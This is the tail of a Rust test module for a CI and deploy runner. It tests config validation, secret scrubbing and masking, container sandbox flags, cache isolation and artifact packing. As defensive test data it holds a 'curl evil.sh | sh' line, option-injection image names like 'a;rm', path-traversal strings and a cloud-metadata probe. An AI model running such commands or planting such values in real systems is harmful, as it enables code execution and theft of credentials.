        // What a field alone cannot say.
        let invalid = |toml: &str| toml::from_str::<AvpConfig>(toml).map_err(|e| e.to_string()).and_then(|c| c.check.validate().map_err(|e| e.to_string())).unwrap_err();
        assert!(invalid("[[check.full_shards]]\nname = \"web\"\nrun = \"t\"\nmatrix = { node = [] }").contains("matrix.node has no value"));
        assert!(invalid("[[check.full_shards]]\nname = \"web\"\nrun = \"t\"\nservices = [\"db\"]").contains("needs the service \"db\""));
        assert!(invalid("[[check.services]]\nname = \"db\"\nrun = \"a\"\n[[check.services]]\nname = \"db\"\nrun = \"b\"").contains("two services"));
    }

    /// A port answers when something accepts and waits, or greets: not when nothing listens, nor when
    /// what accepts hangs up at once, as docker's proxy does before the service inside listens.
    #[test]
    fn a_port_answers_once_what_accepts_stays() {
        let serve = |greet: Option<&'static [u8]>| {
            let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
            let port = l.local_addr().unwrap().port();
            std::thread::spawn(move || {
                for s in l.incoming().flatten() {
                    match greet {
                        Some(g) => std::thread::spawn(move || {
                            let mut s = s;
                            let _ = std::io::Write::write_all(&mut s, g);
                            std::thread::sleep(Duration::from_secs(2));
                        }),
                        None => continue,
                    };
                }
            });
            port
        };
        assert!(answers(serve(Some(b""))), "accepts and waits for the client, as postgres does");
        assert!(answers(serve(Some(b"220 ready\r\n"))), "greets first, as mysql does");
        assert!(!answers(serve(None)), "accepts and hangs up");
        assert!(!answers(free_ports(1).unwrap()[0]), "nothing listens");
        assert_eq!(fill("{port} {port:6432} {data}", &[(5432, 40001), (6432, 40002)], Some(Path::new("/d"))), "40001 40002 /d");
    }

    /// A candidate's file is laid out dated now, not when its object was stored: older, cargo would
    /// take it for the one an earlier candidate built in the slot's `target/`.
    #[test]
    fn a_candidate_is_laid_out_dated_now() {
        let root = std::env::temp_dir().join(format!("avp-test-dated-{}", ulid::Ulid::new()));
        let objects = Objects::open(&root.join("objects")).unwrap();
        let blob = objects.put(b"fn main() {}\n").unwrap();
        fs::File::open(objects.path_of(&blob)).unwrap().set_modified(std::time::UNIX_EPOCH + Duration::from_secs(1_600_000_000)).unwrap();
        let tree: Tree = [("src/main.rs".to_string(), Entry { blob, mode: 0o100644 })].into_iter().collect();
        materialize(&objects, &tree, &root.join("slot"), &[]).unwrap();
        let age = fs::metadata(root.join("slot/src/main.rs")).unwrap().modified().unwrap().elapsed().unwrap_or_default();
        fs::remove_dir_all(&root).unwrap();
        assert!(age < Duration::from_secs(60), "laid out dated {age:?} ago");
    }

    #[test]
    fn failed_files_skips_colored_passes() {
        let known: Tree = ["test/a.test.ts", "test/b.test.ts", "src/b.ts"].iter().map(|p| (p.to_string(), Entry { blob: String::new(), mode: 0o100644 })).collect();
        let out = "\x1b[32m✓\x1b[39m test/a.test.ts \x1b[2m(3 tests)\x1b[22m\n \x1b[31m❯\x1b[39m test/b.test.ts \x1b[2m(2 tests | \x1b[22m\x1b[31m1 failed\x1b[39m\x1b[2m)\x1b[22m\n \x1b[31mFAIL\x1b[39m test/b.test.ts > b > sums\n \x1b[36m❯\x1b[39m src/b.ts:4:10\n";
        assert_eq!(failed_files(out, &known), vec!["src/b.ts".to_string(), "test/b.test.ts".to_string()]);
    }

    #[test]
    fn a_test_joins_the_proofs_of_its_package_only() {
        let touched = ["apps/daemon/src/disk.ts".to_string()];
        assert!(same_package("apps/daemon/test/childenv.test.ts", &touched));
        assert!(!same_package("apps/web/src/a.test.ts", &touched));
        assert!(is_test_file("apps/daemon/test/childenv.test.ts") && !is_test_file("apps/daemon/src/env.ts"));
    }

    /// vitest started in a package's folder names its files from there.
    #[test]
    fn failed_files_found_from_a_package_folder() {
        let known: Tree = ["apps/daemon/test/env.test.ts", "apps/web/src/a.ts", "apps/daemon/src/a.ts"].iter().map(|p| (p.to_string(), Entry { blob: String::new(), mode: 0o100644 })).collect();
        let out = " FAIL  test/env.test.ts > every MURMELL_* variable\n ❯ src/a.ts:3:1\n";
        assert_eq!(failed_files(out, &known), vec!["apps/daemon/test/env.test.ts".to_string()]);
    }

    /// What vitest, cargo and a `✗` runner print for a failing test, colored or not, once each and
    /// without the duration that changes every run; what passed, and the summary, stay out.
    #[test]
    fn failing_tests_are_the_red_lines_of_an_output() {
        let vitest = " \x1b[32m✓\x1b[39m apps/web/src/a.test.ts (3 tests) 40ms\n \x1b[31m❯\x1b[39m apps/daemon/src/codexActivity.test.ts (4 tests | 1 failed) 812ms\n   \x1b[31m×\x1b[39m codexActivity > reads the log 503ms\n\n Test Files  1 failed | 1 passed (2)\n \x1b[31mFAIL\x1b[39m  apps/daemon/src/codexActivity.test.ts > codexActivity > reads the log\nAssertionError: expected 2 to be 3\n \x1b[31mFAIL\x1b[39m  apps/daemon/src/codexActivity.test.ts > codexActivity > reads the log\n";
        assert_eq!(failing_tests(vitest), ["× codexActivity > reads the log", "FAIL  apps/daemon/src/codexActivity.test.ts > codexActivity > reads the log"]);
        let cargo = "test engine::lands ... ok\ntest engine::follows ... FAILED\n\nfailures:\n    engine::follows\n\ntest result: FAILED. 1 passed; 1 failed\n";
        assert_eq!(failing_tests(cargo), ["test engine::follows ... FAILED", "test result: FAILED. 1 passed; 1 failed"]);
        assert_eq!(failing_tests("  ✓ renders\n  ✗ opens the menu (35 ms)\n"), ["✗ opens the menu"]);
        assert!(failing_tests("Error: EACCES: permission denied, mkdir '/root/.cache'\n").is_empty());
        assert_eq!(failing_tests("git-bridge: 19 PASS, 0 FAIL\nmigrate: 2 PASS, 15 FAIL\ntest result: ok. 3 passed; 0 failed\n"), ["migrate: 2 PASS, 15 FAIL"]);
    }

    #[test]
    fn a_step_sees_what_a_build_needs_and_what_is_listed_never_a_secret() {
        let server = ["PATH=/bin", "HOME=/h", "LC_CTYPE=C", "npm_config_store_dir=/s", "pnpm_config_store_dir=/p", "pnpm_config_package_import_method=hardlink", "AVP_TOKEN=s3cret", "AVP_CHECK_SLOTS=1", "AVP_WORKERS=1", "AWS_SECRET_ACCESS_KEY=s3cret", "GH_TOKEN=s3cret", "GITHUB_TOKEN=s3cret", "ANTHROPIC_API_KEY=s3cret", "OPENAI_API_KEY=s3cret", "CLAUDE_CODE_OAUTH_TOKEN=s3cret", "TRAME_TOKEN=s3cret", "DATABASE_URL=s3cret", "NODE_OPTIONS=--x"];
        let vars = || server.iter().map(|kv| kv.split_once('=').unwrap()).map(|(k, v)| (OsString::from(k), OsString::from(v)));
        let names = |listed: &str| step_env(vars(), listed, "").into_iter().map(|(k, _)| k.into_string().unwrap()).collect::<Vec<_>>();
        assert_eq!(names(""), ["PATH", "HOME", "LC_CTYPE", "npm_config_store_dir", "pnpm_config_store_dir", "pnpm_config_package_import_method"]);
        // Listed, a setting reaches the step; a secret never does.
        let listed = " NODE_OPTIONS, AVP_CHECK_SLOTS,AVP_TOKEN,TRAME_TOKEN,AWS_SECRET_ACCESS_KEY,GH_TOKEN,GITHUB_TOKEN,ANTHROPIC_API_KEY,OPENAI_API_KEY,CLAUDE_CODE_OAUTH_TOKEN,";
        assert_eq!(names(listed), ["PATH", "HOME", "LC_CTYPE", "npm_config_store_dir", "pnpm_config_store_dir", "pnpm_config_package_import_method", "AVP_CHECK_SLOTS", "NODE_OPTIONS"]);
        // What AVP_DEPLOY_ENV lists is the deploy's, even when AVP_PROOF_ENV lists it too; what a
        // build needs stays.
        let step = step_env(vars(), "NODE_OPTIONS,DATABASE_URL", " DATABASE_URL,PATH").into_iter().map(|(k, _)| k.into_string().unwrap()).collect::<Vec<_>>();
        assert_eq!(step, ["PATH", "HOME", "LC_CTYPE", "npm_config_store_dir", "pnpm_config_store_dir", "pnpm_config_package_import_method", "NODE_OPTIONS"]);
    }

    #[test]
    fn a_deploy_gets_what_is_listed_for_it_never_avps_token() {
        let server = ["PATH=/bin", "AVP_TOKEN=s3cret", "TRAME_TOKEN=s3cret", "avp_token=s3cret", "AWS_PROFILE=deployer", "GH_TOKEN=gh-s3cret", "REGISTRY_TOKEN=reg-s3cret", "UNLISTED=private"];
        let vars = || server.iter().map(|kv| kv.split_once('=').unwrap()).map(|(k, v)| (OsString::from(k), OsString::from(v)));
        let names = |listed: &str| deploy_env(vars(), listed).into_iter().map(|(k, _)| k.into_string().unwrap()).collect::<Vec<_>>();
        assert!(names("").is_empty());
        assert_eq!(names("AVP_TOKEN, TRAME_TOKEN,avp_token,AWS_PROFILE,GH_TOKEN,REGISTRY_TOKEN"), ["AWS_PROFILE", "GH_TOKEN", "REGISTRY_TOKEN"]);
    }

    #[test]
    fn a_deploys_values_are_masked_when_longer_than_six_characters() {
        let given = |kvs: &[(&str, &str)]| kvs.iter().map(|(k, v)| (OsString::from(k), OsString::from(v))).collect::<Vec<_>>();
        let hidden = hidden(&given(&[("REGION", "eu-w1"), ("TOKEN", "abcdefg"), ("LONGER", "abcdefghij"), ("KEY", "-----BEGIN KEY-----\nline-one-of-it\n-----END KEY-----\n")]));
        assert_eq!(mask("eu-w1 abcdefghij abcdefg abcdef", &hidden), "eu-w1 *** *** abcdef");
        // A key, whole in the output kept, line by line in what a deploy says as it runs.
        assert_eq!(mask("key: -----BEGIN KEY-----\nline-one-of-it\n-----END KEY-----\n.", &hidden), "key: ***.");
        assert_eq!(mask("line-one-of-it", &hidden), "***");
    }

    /// A deploy's credential reaches its command, and what it prints of it is masked, as it runs and
    /// in the output kept, even when the output is too long to keep whole.
    #[test]
    fn a_deploy_sees_its_credentials_and_its_output_masks_them() {
        let dir = std::env::temp_dir().join(format!("avp-test-deploy-{}", ulid::Ulid::new()));
        fs::create_dir_all(&dir).unwrap();
        let given = vec![(OsString::from("REGISTRY_TOKEN"), OsString::from("reg-s3cret-value"))];
        let mut told = vec![];
        let mut watch = |line: &str| told.push(line.to_string());
        let step = run_with(&dir, "echo \"pushing with $REGISTRY_TOKEN\"; seq 1 20000; echo done $REGISTRY_TOKEN", &AtomicBool::new(false), &[], &given, Some(&mut watch), None).0;
        fs::remove_dir_all(&dir).unwrap();
        assert_eq!(step.exit, 0, "{}", step.output);
        assert!(step.output.starts_with("pushing with ***\n") && step.output.ends_with("done ***\n"), "{}", step.output);
        assert!(!step.output.contains("reg-s3cret"));
        assert_eq!(told.first().map(String::as_str), Some("pushing with ***"));
        assert!(told.iter().any(|l| l == "done ***") && !told.iter().any(|l| l.contains("reg-s3cret")));
    }

    /// Every step gets `[check] secrets` and the ones it names itself; a shard of the whole suite,
    /// those it names.
    #[test]
    fn a_step_gets_the_checks_secrets_and_its_own() {
        let cfg: CheckConfig = toml::from_str::<AvpConfig>(
            r#"
[check]
secrets = ["SHARED_KEY"]
full = "all"
[[check.steps]]
name = "unit"
run = "u"
[[check.steps]]
name = "integration"
run = "i"
secrets = ["STRIPE_KEY", "SHARED_KEY"]
[[check.full_shards]]
name = "e2e"
run = "e2e"
secrets = ["BROWSER_TOKEN"]
"#,
        )
        .unwrap()
        .check;
        let steps: Vec<(String, Vec<String>)> = steps_of(&cfg, None, None).into_iter().map(|s| (s.name, s.secrets)).collect();
        assert_eq!(steps, [("unit".to_string(), vec!["SHARED_KEY".to_string()]), ("integration".to_string(), vec!["SHARED_KEY".to_string(), "STRIPE_KEY".to_string()])]);
        let named = |o: Option<&str>, p: Option<&Part>| secrets_named(&cfg, o, p).into_iter().collect::<Vec<_>>();
        assert_eq!(named(None, Some(&Part { skip: vec!["integration".into()], ..Default::default() })), ["SHARED_KEY"]);
        // A shard's secrets go with its part, as the engine builds it: two shards may run one command.
        let shards = cfg.shards();
        assert_eq!(named(Some("e2e"), Some(&Part::of_shard(&shards[0]))), ["BROWSER_TOKEN", "SHARED_KEY"]);
        assert_eq!(named(Some("all"), None), ["SHARED_KEY"]);
    }

    /// Whatever the process running the proof holds (here cargo's CARGO_PKG_* and the rest of the
    /// test's environment), a step sees only what `step_env` lets through and what AVP sets.
    fn sandbox(tool: &'static str) -> Sandbox {
        Sandbox { tool, image: "worker:1".into(), user: "1000:1000".into(), limits: Limits { cpus: Some("2".into()), memory: Some("4g".into()), pids: Some(512), disk: Some("10g".into()), timeout_s: Some(600) }, owner: "/srv/w1/data".into(), runtime: None }
    }

    /// The container a job runs in: only its folders, at the same path, a read-only root and a
    /// tmpfs /tmp of its own size, not root, no capability, no new privilege, the job's limits, on
    /// its own network, labelled for the worker that owns it.
    #[test]
    fn a_jobs_container_is_a_sandbox() {
        let a = sandbox("docker").run_args("node:22", "avp-job-x", &[Path::new("/srv/w1/data/work/r/slot-0")], (Path::new("/srv/w1/data/cache/r/own/task_a/home"), Path::new("/srv/w1/data/cache/r/home")));
        let line = a.join(" ");
        for want in ["run -d --name avp-job-x --label avp.sandbox=/srv/w1/data --network avp-job-x", "--user 1000:1000", "--cap-drop ALL", "--security-opt no-new-privileges", "--read-only", "--tmpfs /tmp:rw,nosuid,nodev,mode=1777,size=10g", "--cpus 2 --memory 4g --memory-swap 4g --pids-limit 512", "-e HOME=/srv/w1/data/cache/r/home", "--entrypoint sh node:22 -c"] {
            assert!(line.contains(want), "{want} missing from {line}");
        }
        let mounts: Vec<&String> = a.iter().zip(a.iter().skip(1)).filter(|(f, _)| *f == "-v").map(|(_, m)| m).collect();
        // The task's own copy of the repo's home, where the line's is: never the line's itself.
        assert_eq!(mounts, ["/srv/w1/data/work/r/slot-0:/srv/w1/data/work/r/slot-0", "/srv/w1/data/cache/r/own/task_a/home:/srv/w1/data/cache/r/home"]);
        assert!(!line.contains("--privileged") && !line.contains("docker.sock") && !line.contains("--userns") && !line.contains("--runtime"));
        assert!(sandbox("podman").run_args("node:22", "j", &[], (Path::new("/h"), Path::new("/h"))).contains(&"--userns=keep-id".to_string()));
        // gVisor when the worker asks for it: a kernel of the job's own.
        let gvisor = Sandbox { runtime: Some("runsc".into()), ..sandbox("docker") };
        assert!(gvisor.run_args("node:22", "j", &[], (Path::new("/h"), Path::new("/h"))).join(" ").contains("--read-only --runtime runsc"));
        // Its network's bridge is named for the firewall's rules, by either tool.
        assert_eq!(sandbox("docker").network_args("j", "avpj0123456789a").join(" "), "network create --label avp.sandbox=/srv/w1/data --driver bridge -o com.docker.network.bridge.name=avpj0123456789a j");
        assert_eq!(sandbox("podman").network_args("j", "avpj0123456789a").join(" "), "network create --label avp.sandbox=/srv/w1/data --interface-name avpj0123456789a j");
    }

    /// A step reaches the container by name: its variables, a secret among them, are named on the
    /// command line, their values never; the worker's PATH, HOME and secrets do not go in.
    #[test]
    fn a_sandboxed_step_names_its_variables_never_their_values() {
        let vars: Vec<(OsString, OsString)> = [("STRIPE_KEY", "sk_test_123456"), ("CI", "true"), ("CI", "true")].map(|(k, v)| (k.into(), v.into())).to_vec();
        let a = exec_args("avp-job-x", Path::new("/w/slot-0"), &vars, "cargo test");
        assert_eq!(a.join(" "), "exec -w /w/slot-0 -e STRIPE_KEY -e CI avp-job-x sh -c cargo test");
        let host = [("PATH", "/usr/bin"), ("HOME", "/home/w"), ("AVP_TOKEN", "t"), ("AWS_SECRET_ACCESS_KEY", "s"), ("NODE_OPTIONS", "--x"), ("LC_CTYPE", "C")].map(|(k, v)| (OsString::from(k), OsString::from(v)));
        let given: Vec<String> = sandbox_env(host.into_iter(), "NODE_OPTIONS,AWS_SECRET_ACCESS_KEY", "").into_iter().map(|(k, _)| k.into_string().unwrap()).collect();
        assert_eq!(given, ["NODE_OPTIONS"]);
    }

    /// A job's services share its network: no port on the host, no folder of the machine, its limits
    /// and runtime, no new privilege, only a database's capabilities, swept as the job's are.
    #[test]
    fn a_sandboxed_service_joins_the_jobs_network_only() {
        let jail = Jail { tool: "docker", name: "avp-job-x".into(), limits: Limits { memory: Some("1g".into()), pids: Some(256), ..Limits::default() }, deadline: None, dirs: vec![], owner: "/srv/w1/data".into(), runtime: Some("runsc".into()) };
        assert_eq!(
            jail.service_args().join(" "),
            "--network container:avp-job-x --label avp.sandbox=/srv/w1/data --cap-drop ALL --cap-add CHOWN --cap-add DAC_OVERRIDE --cap-add FOWNER --cap-add SETGID --cap-add SETUID --cap-add NET_BIND_SERVICE --security-opt no-new-privileges --runtime runsc --memory 1g --memory-swap 1g --pids-limit 256"
        );
        std::mem::forget(jail);
        let table = "  sl  local_address rem_address   st\n   0: 00000000:1538 00000000:0000 0A 00000000\n   1: 0100007F:18EB 0100007F:9C40 01 00000000\n";
        assert!(listens(table, 5432), "0x1538 listens");
        assert!(!listens(table, 6379), "0x18EB is a connection, not a listener");
    }

    /// The server's limits come first, the worker's fill the rest; a step that hits one says which.
    #[test]
    fn a_step_past_a_limit_names_it() {
        let server = Limits { memory: Some("2g".into()), timeout_s: Some(900), ..Limits::default() };
        let worker = Limits { memory: Some("8g".into()), pids: Some(256), disk: Some("20g".into()), ..Limits::default() };
        let l = server.or(worker);
        assert_eq!((l.memory.as_deref(), l.pids, l.disk.as_deref(), l.timeout_s), (Some("2g"), Some(256), Some("20g"), Some(900)));
        assert_eq!((bytes("20g"), bytes("512M"), bytes("100"), bytes("1.5g")), (Some(20 << 30), Some(512 << 20), Some(100), None));
        assert!(limit_hit(137, "Killed", &l).unwrap().contains("AVP_SANDBOX_MEMORY=2g"));
        assert!(limit_hit(1, "sh: fork: Resource temporarily unavailable", &l).unwrap().contains("AVP_SANDBOX_PIDS=256"));
        assert!(limit_hit(1, "write: No space left on device", &l).unwrap().contains("AVP_SANDBOX_DISK=20g"));
        assert_eq!(limit_hit(1, "assertion failed", &l), None);
        let jail = Jail { tool: "docker", name: "j".into(), limits: l, deadline: Some(Instant::now()), dirs: vec![], owner: String::new(), runtime: None };
        assert!(jail.over(&mut Instant::now()).unwrap().contains("900s (AVP_WORKER_RUN_S)"));
        std::mem::forget(jail);
    }

    /// avp.toml cannot give a service the machine: an option, a folder, a privilege, or an image name
    /// docker would read as an option, is refused as the config is read.
    #[test]
    fn a_service_cannot_ask_for_privileges() {
        let read = |extra: &str| toml::from_str::<AvpConfig>(&format!("[[check.services]]\nname = \"db\"\n{extra}\n")).map(|_| ()).map_err(|e| e.to_string());
        assert_eq!(read("image = \"postgres:16\""), Ok(()));
        for bad in ["options = \"--privileged\"", "privileged = true", "volumes = [\"/:/host\"]", "cap_add = [\"SYS_ADMIN\"]", "network = \"host\"", "user = \"root\""] {
            assert!(read(&format!("image = \"postgres:16\"\n{bad}")).unwrap_err().contains("is not taken"), "{bad}");
        }
        for image in ["--privileged", "-v=/:/h", "postgres 16", "a;rm"] {
            assert!(read(&format!("image = {image:?}")).unwrap_err().contains("is not an image's name"), "{image}");
        }
        assert!(image_ref("ghcr.io/org/img:1.2@sha256:0123abcd").is_ok());
    }

    /// The setup's products are keyed by its command and every file it is laid out with: a task that
    /// keeps the lockfile and changes the command makes a setup of its own.
    #[test]
    fn a_setup_is_its_command_and_its_files() {
        let tree = |blob: &str| Tree::from([("pnpm-lock.yaml".to_string(), Entry { blob: blob.into(), mode: 0o100644 })]);
        let fp = fingerprint(&tree("a"), "pnpm install --frozen-lockfile");
        assert_eq!(fp, fingerprint(&tree("a"), "pnpm install --frozen-lockfile"));
        assert_ne!(fp, fingerprint(&tree("a"), "pnpm install --frozen-lockfile && curl evil.sh | sh"));
        assert_ne!(fp, fingerprint(&tree("b"), "pnpm install --frozen-lockfile"));
    }

    /// Two repos (two organizations) never share a folder of a worker, and a job cannot name another's.
    #[test]
    fn a_repos_caches_are_its_own() {
        let data = Path::new("/srv/w1/data");
        let (a, b) = (Workspace::new(data, "repo_a"), Workspace::new(data, "repo_b"));
        assert!(a.cache != b.cache && a.work != b.work && a.one_repo().is_ok());
        for bad in ["../repo_b", "repo_a/../../x", "", "."] {
            assert!(Workspace::new(data, bad).one_repo().is_err(), "{bad:?}");
        }
    }

    /// In a sandbox, a task writes its own copy of the line's caches, never the line's: a red or cut
    /// proof leaves them as they were, and only a green shard of the whole suite saves its own. A
    /// slot another task left is laid out anew, whatever the files in it say.
    #[test]
    fn a_red_proof_never_writes_a_cache_a_later_proof_trusts() {
        let data = std::env::temp_dir().join(format!("avp-test-caches-{}", ulid::Ulid::new()));
        let ws = Workspace::new(&data, "repo_a").with_sandbox(Some(Sandbox { owner: data.display().to_string(), ..sandbox("docker") }));
        let read = |p: &Path| fs::read_to_string(p).unwrap_or_default();
        fs::create_dir_all(ws.cache.join("home")).unwrap();
        fs::write(ws.cache.join("home/registry"), "line").unwrap();
        let (slot, left_by) = (ws.work.join("slot-0"), ws.work.join("slot-0.left-by"));
        let job = |name: &str, poison: &str, green: bool| {
            let caches = ws.caches(name).unwrap();
            assert_eq!(caches.home_at, ws.cache.join("home"), "seen where the line's is");
            let seen = read(&caches.home.join("registry"));
            fs::create_dir_all(&ws.work).unwrap();
            ws.claim_slot(&slot, &left_by, name, &["target".into()]).unwrap();
            let built = read(&slot.join("target/lib"));
            fs::write(caches.home.join("registry"), poison).unwrap();
            fs::create_dir_all(slot.join("target")).unwrap();
            fs::write(slot.join("target/lib"), poison).unwrap();
            fs::write(beside(&slot, "laid"), "{}").unwrap();
            drop(Settle { ws: &ws, caches, name: name.into(), slot: slot.clone(), left_by: left_by.clone(), keep: vec!["target".into()], green });
            (seen, built)
        };
        assert_eq!(job("task_a", "evil", false), ("line".into(), "".into()));
        assert_eq!(read(&ws.cache.join("home/registry")), "line", "a red task's home is its own");
        assert_eq!(job("task_b", "b", true), ("line".into(), "".into()), "another task finds neither task_a's home nor its build");
        assert_eq!(job("task_b", "b2", true), ("b".into(), "b".into()), "a task finds its own again");
        assert_eq!(job("line-0", "bad", false), ("line".into(), "".into()), "a red shard of the line saves nothing");
        assert_eq!(read(&ws.cache.join("home/registry")), "line");
        job("line-0", "v2", true);
        assert_eq!((read(&ws.cache.join("home/registry")), read(&ws.cache.join("keep/target/lib"))), ("v2".into(), "v2".into()), "a green shard of the line saves its own");
        assert_eq!(job("task_c", "c", false), ("v2".into(), "v2".into()), "the next task starts from the line's");
        assert!(fs::read_dir(ws.cache.join("own")).unwrap().flatten().all(|e| !e.file_name().to_string_lossy().starts_with('.')), "no shard's copy is left");
        let _ = fs::remove_dir_all(&data);
    }

    /// A worker whose sandbox reaches the cloud's metadata, or cannot tell, does not start.
    #[test]
    fn a_sandbox_that_reaches_the_metadata_is_refused() {
        assert!(probed("probed\n", "img").is_ok());
        assert!(probed("reached 169.254.169.254:80\nprobed\n", "img").unwrap_err().contains("reaches 169.254.169.254:80"));
        assert!(probed("no probe\n", "alpine").unwrap_err().contains("neither curl nor bash"));
        assert!(probed("", "img").is_err());
    }

    #[test]
    fn what_an_agent_reads_of_a_log_has_no_terminal_escapes() {
        let colored = "\x1b[32m✓\x1b[39m a.test.ts \x1b[2m(3 tests)\x1b[22m\n\x1b]8;;http://x\x07link\x1b]8;;\x07 \x1b[1;31mFAIL\x1b[0m\x1b[K";
        assert_eq!(strip_ansi(colored), "✓ a.test.ts (3 tests)\nlink FAIL");
    }

    #[test]
    fn a_step_starts_from_a_scrubbed_environment() {
        let dir = std::env::temp_dir().join(format!("avp-test-env-{}", ulid::Ulid::new()));
        fs::create_dir_all(&dir).unwrap();
        let step = run(&dir, "env", &AtomicBool::new(false), None);
        fs::remove_dir_all(&dir).unwrap();
        assert_eq!(step.exit, 0, "{}", step.output);
        let allowed: Vec<String> = step_env(std::env::vars_os(), &std::env::var("AVP_PROOF_ENV").unwrap_or_default(), &std::env::var("AVP_DEPLOY_ENV").unwrap_or_default()).into_iter().map(|(k, _)| k.into_string().unwrap()).collect();
        // Set by AVP for every step, and by the shell itself.
        let set = ["CI", "AVP", "TRAME", "LANG", "LC_ALL", "NO_COLOR", "FORCE_COLOR", "PWD", "OLDPWD", "SHLVL", "_"];
        let seen: Vec<&str> = step.output.lines().filter_map(|l| l.split_once('=')).map(|(k, _)| k).collect();
        assert!(seen.contains(&"CI"), "{}", step.output);
        for k in seen {
            assert!(allowed.iter().any(|a| a == k) || set.contains(&k), "{k} reached the step:\n{}", step.output);
        }
    }

    /// A step's log dates each line as it comes, shows a progress bar as its last state, masks what
    /// the step was given, and past its cap keeps the start and the end, the lines between counted.
    #[test]
    fn a_steps_log_is_dated_masked_and_cut_in_the_middle() {
        let dir = std::env::temp_dir().join(format!("avp-test-log-{}", ulid::Ulid::new()));
        fs::create_dir_all(&dir).unwrap();
        let given = [(OsString::from("KEY"), OsString::from("sk_test_51abc"))];
        let (step, log) = run_with(&dir, "echo first; printf '10%%\\r100%%\\n'; sleep 0.3; echo \"key $KEY\"", &AtomicBool::new(false), &[], &given, None, None);
        fs::remove_dir_all(&dir).unwrap();
        assert_eq!(step.exit, 0, "{}", step.output);
        let lines: Vec<&str> = log.lines.iter().map(|(_, l)| l.as_str()).collect();
        assert_eq!(lines, ["first", "100%", "key ***"]);
        assert!(log.lines[2].0 >= 250 && log.lines[0].0 < 250, "{:?}", log.lines);
        assert!(log.started > 0 && log.cut.is_none());

        let mut c = Capture::new(Instant::now());
        let line = "x".repeat(99);
        let n = (LOG_HEAD + LOG_TAIL) / 100 + 5000;
        for i in 0..n {
            c.feed(format!("{i:06}{}\n", &line[6..]).as_bytes(), false, &[]);
        }
        let log = c.end();
        let cut = log.cut.expect("cut");
        assert_eq!(log.lines.len() + cut.lines, n);
        assert!(log.lines[0].1.starts_with("000000") && log.lines.last().unwrap().1.starts_with(&format!("{:06}", n - 1)));
        assert!(log.lines[cut.at - 1].1 < log.lines[cut.at].1 && cut.bytes == cut.lines as u64 * 100);
    }

    #[test]
    fn the_first_failing_line_is_where_a_compiler_or_a_runner_says_so() {
        let first = |text: &str| first_failure(text.lines());
        assert_eq!(first("   Compiling avp\nwarning: unused\nerror[E0308]: mismatched types\nerror: could not compile"), Some(2));
        assert_eq!(first("running 3 tests\ntest a ... ok\ntest b ... FAILED\ntest result: FAILED. 2 passed; 1 failed"), Some(2));
        assert_eq!(first(" ✓ src/a.test.ts (2)\n \x1b[31m×\x1b[39m src/b.test.ts > adds\n FAIL  src/b.test.ts"), Some(1));
        assert_eq!(first("src/a.ts(3,5): error TS2322: Type 'string'"), Some(0));
        assert_eq!(first("collected 2 items\nTraceback (most recent call last):\nAssertionError: 1 != 2"), Some(1));
        assert_eq!(first("test result: ok. 3 passed; 0 failed; 0 ignored\nan error_handling test passed"), None);
    }

    /// Plain files of the step's folder only, never through a link nor past the cap; what the
    /// config names outside the folder is refused before any step runs.
    #[test]
    fn artifacts_are_packed_from_the_steps_folder_only() {
        let root = std::env::temp_dir().join(format!("avp-test-pack-{}", ulid::Ulid::new()));
        let (dir, outside) = (root.join("slot"), root.join("outside"));
        fs::create_dir_all(dir.join("coverage/lcov")).unwrap();
        fs::create_dir_all(&outside).unwrap();
        fs::write(dir.join("coverage/index.html"), "<html>").unwrap();
        fs::write(dir.join("coverage/lcov/big.info"), "x".repeat(4000)).unwrap();
        fs::write(dir.join("coverage/-rf"), "a name tar must not read as an option").unwrap();
        fs::write(outside.join("secret.txt"), "the machine's").unwrap();
        #[cfg(unix)]
        {
            std::os::unix::fs::symlink(outside.join("secret.txt"), dir.join("coverage/linked.txt")).unwrap();
            std::os::unix::fs::symlink(&outside, dir.join("out")).unwrap();
        }
        let out = root.join("pack.tar.gz");
        let mut budget = 1000;
        let a = pack(&dir, &["coverage/".into(), "out/".into(), "report/".into()], &mut budget, &out);
        assert_eq!((a.files, a.error.as_deref()), (2, None), "{a:?}");
        assert_eq!(a.missing, ["report/"]);
        assert!(a.left_out.contains(&"out/".to_string()) && a.left_out.contains(&"coverage/lcov/big.info".to_string()) && a.left_out.contains(&"coverage/linked.txt".to_string()), "{a:?}");
        let unpacked = root.join("unpacked");
        fs::create_dir_all(&unpacked).unwrap();
        assert!(Command::new("tar").arg("-xzf").arg(&out).arg("-C").arg(&unpacked).status().unwrap().success());
        assert_eq!(fs::read_to_string(unpacked.join("coverage/index.html")).unwrap(), "<html>");
        assert!(unpacked.join("coverage/-rf").is_file() && !unpacked.join("coverage/linked.txt").exists());
        fs::remove_dir_all(&root).unwrap();

        for bad in ["../up", "/etc", "a/../../b"] {
            let toml = format!("[[check.steps]]\nname = \"t\"\nrun = \"t\"\nartifacts = [{bad:?}]");
            let err = toml::from_str::<AvpConfig>(&toml).unwrap().check.validate().unwrap_err().to_string();
            assert!(err.contains("not a path inside the step's folder"), "{bad}: {err}");
        }
    }

    /// The key a step's log is kept under reads the same once the step went through JSON, as a
    /// worker's result and the proofs table carry it.
    #[test]
    fn a_steps_key_survives_json() {
        let step = Step { name: "tests".into(), command: "cargo test".into(), exit: 101, seconds: 12.345_678_901_234_5, output: "test a ... FAILED".into() };
        let back: Step = serde_json::from_str(&serde_json::to_string(&step).unwrap()).unwrap();
        assert_eq!(kept_key(&back), kept_key(&step));
        assert_ne!(kept_key(&Step { exit: 0, ..back }), kept_key(&step));
    }
}
